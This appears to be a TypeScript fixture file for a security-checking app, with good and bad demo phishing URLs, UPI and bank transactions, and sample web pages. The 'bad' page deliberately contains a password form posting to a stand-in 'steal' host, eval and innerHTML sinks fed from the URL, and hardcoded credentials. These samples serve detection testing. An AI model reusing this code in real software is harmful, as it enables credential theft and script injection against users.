export type DemoKind = "good" | "bad";

export interface PhishingDemo {
  label: string;
  kind: DemoKind;
  url: string;
  note: string;
}

export const PHISHING_DEMOS: PhishingDemo[] = [
  {
    label: "Good demo 1",
    kind: "good",
    url: "https://www.wikipedia.org/",
    note: "A short HTTPS address on a well-known domain with no credential bait.",
  },
  {
    label: "Good demo 2",
    kind: "good",
    url: "https://github.com/features/actions",
    note: "HTTPS, a normal host structure and no impersonation or payment language.",
  },
  {
    label: "Bad demo 1",
    kind: "bad",
    url: "http://paypal-secure-login.verify-account-update.com/login?user=12345",
    note: "Brand impersonation, urgent account wording and no HTTPS.",
  },
  {
    label: "Bad demo 2",
    kind: "bad",
    url: "http://192.168.1.15/secure-bank-login/verify.php?id=8891",
    note: "A raw IP address, a bank login path and a verification prompt over HTTP.",
  },
];

export interface UpiDemo {
  label: string;
  kind: DemoKind;
  bank: string;
  txnId: string;
  amount: string;
  beneficiary: string;
  note: string;
}

export const UPI_DEMOS: UpiDemo[] = [
  {
    label: "Good demo 1",
    kind: "good",
    bank: "State Bank of India",
    txnId: "TXN9A2F4C1B",
    amount: "100",
    beneficiary: "Rahul Sharma",
    note: "A completed SBI transaction with the correct amount and beneficiary.",
  },
  {
    label: "Good demo 2",
    kind: "good",
    bank: "HDFC Bank",
    txnId: "TXN7B8D2E3F",
    amount: "1000",
    beneficiary: "Priya Verma",
    note: "A completed HDFC transaction that matches every field.",
  },
  {
    label: "Bad demo 1",
    kind: "bad",
    bank: "State Bank of India",
    txnId: "TXN0000FAKE",
    amount: "5000",
    beneficiary: "Unknown Seller",
    note: "The transaction ID does not exist in the bank database.",
  },
  {
    label: "Bad demo 2",
    kind: "bad",
    bank: "State Bank of India",
    txnId: "TXN9A2F4C1B",
    amount: "9000",
    beneficiary: "Unknown Seller",
    note: "A real transaction ID with a forged amount and beneficiary.",
  },
];

export interface BankDemo {
  label: string;
  kind: DemoKind;
  txnId: string;
  amount: number;
  beneficiary: string;
  account: string;
  ifsc: string;
  status: "completed" | "pending" | "failed";
  note: string;
}

export const BANK_DEMOS: BankDemo[] = [
  {
    label: "Good txn 1",
    kind: "good",
    txnId: "TXNGOOD001",
    amount: 250,
    beneficiary: "Ananya Rao",
    account: "XXXX4412",
    ifsc: "SBIN0004412",
    status: "completed",
    note: "Verified customer payment",
  },
  {
    label: "Good txn 2",
    kind: "good",
    txnId: "TXNGOOD002",
    amount: 1200,
    beneficiary: "Vikram Singh",
    account: "XXXX8821",
    ifsc: "HDFC0008821",
    status: "completed",
    note: "Verified merchant settlement",
  },
  {
    label: "Bad txn 1",
    kind: "bad",
    txnId: "TXNBAD001",
    amount: 15000,
    beneficiary: "Unknown Beneficiary",
    account: "XXXX0000",
    ifsc: "SBIN0000000",
    status: "failed",
    note: "Failed transfer reported by the fraud desk",
  },
  {
    label: "Bad txn 2",
    kind: "bad",
    txnId: "TXNBAD002",
    amount: 7500,
    beneficiary: "Suspicious Merchant",
    account: "XXXX9999",
    ifsc: "ICIC0009999",
    status: "pending",
    note: "Held for manual review",
  },
];

export interface WebsiteDemo {
  label: string;
  kind: DemoKind;
  url: string;
  html: string;
  note: string;
}

const GOOD_PAGE_ONE = `<!doctype html>
<html lang="en"><head>
<meta charset="utf-8"><title>Northwind Notes</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<link rel="stylesheet" href="/styles.css">
</head><body>
<header><h1>Northwind Notes</h1></header>
<main><p>A small, static documentation site with no scripts or forms.</p><a href="/about">About</a></main>
</body></html>`;

const GOOD_PAGE_TWO = `<!doctype html>
<html lang="en"><head>
<meta charset="utf-8"><title>Field guide</title>
</head><body>
<main><h1>Field guide</h1><p>Plain static content. No scripts, no forms, no third-party resources.</p></main>
</body></html>`;

const BAD_PAGE_TWO = `<!doctype html>
<html lang="en"><head>
<meta charset="utf-8"><title>QuickCash Rewards</title>
<meta name="generator" content="WordPress 4.9.8">
<link rel="stylesheet" href="http://cdn.example.com/bootstrap/3.3.7/css/bootstrap.min.css">
</head><body>
<!-- TODO: remove before launch - admin / SuperSecret123 - db at 10.0.4.12 -->
<nav><a href="/wp-admin">Admin</a><a href="/.env">Env</a><a href="/backup.zip">Backup</a></nav>
<form method="get" action="http://collect.example.net/steal">
  <input type="password" name="password" autocomplete="on" placeholder="Password">
  <button type="submit">Claim reward</button>
</form>
<div id="out"></div>
<script src="http://cdn.example.com/jquery-1.12.4.min.js"></script>
<script>
  var apiKey = "AKIAIOSFODNN7EXAMPLE";
  var p = new URLSearchParams(location.search);
  document.getElementById("out").innerHTML = p.get("q");
  eval(p.get("x") || "void 0");
  console.log("token", apiKey);
</script>
</body></html>`;

// The third sample is the existing deliberately flawed page from the website audit.
import { SAMPLE_PAGE_HTML } from "./website";

export const WEBSITE_DEMOS: WebsiteDemo[] = [
  {
    label: "Good demo 1",
    kind: "good",
    url: "https://northwind-notes.example",
    html: GOOD_PAGE_ONE,
    note: "Static HTTPS page, no scripts or forms, only a same-origin stylesheet.",
  },
  {
    label: "Good demo 2",
    kind: "good",
    url: "https://field-guide.example",
    html: GOOD_PAGE_TWO,
    note: "Minimal static page with no executable or third-party content.",
  },
  {
    label: "Bad demo 1",
    kind: "bad",
    url: "https://alder-demo.example",
    html: SAMPLE_PAGE_HTML,
    note: "Exposed credentials, unsafe sinks, HTTP assets and an outdated CMS.",
  },
  {
    label: "Bad demo 2",
    kind: "bad",
    url: "https://quickcash-rewards.example",
    html: BAD_PAGE_TWO,
    note: "Password form over GET, inline script, leaked key and admin paths.",
  },
];
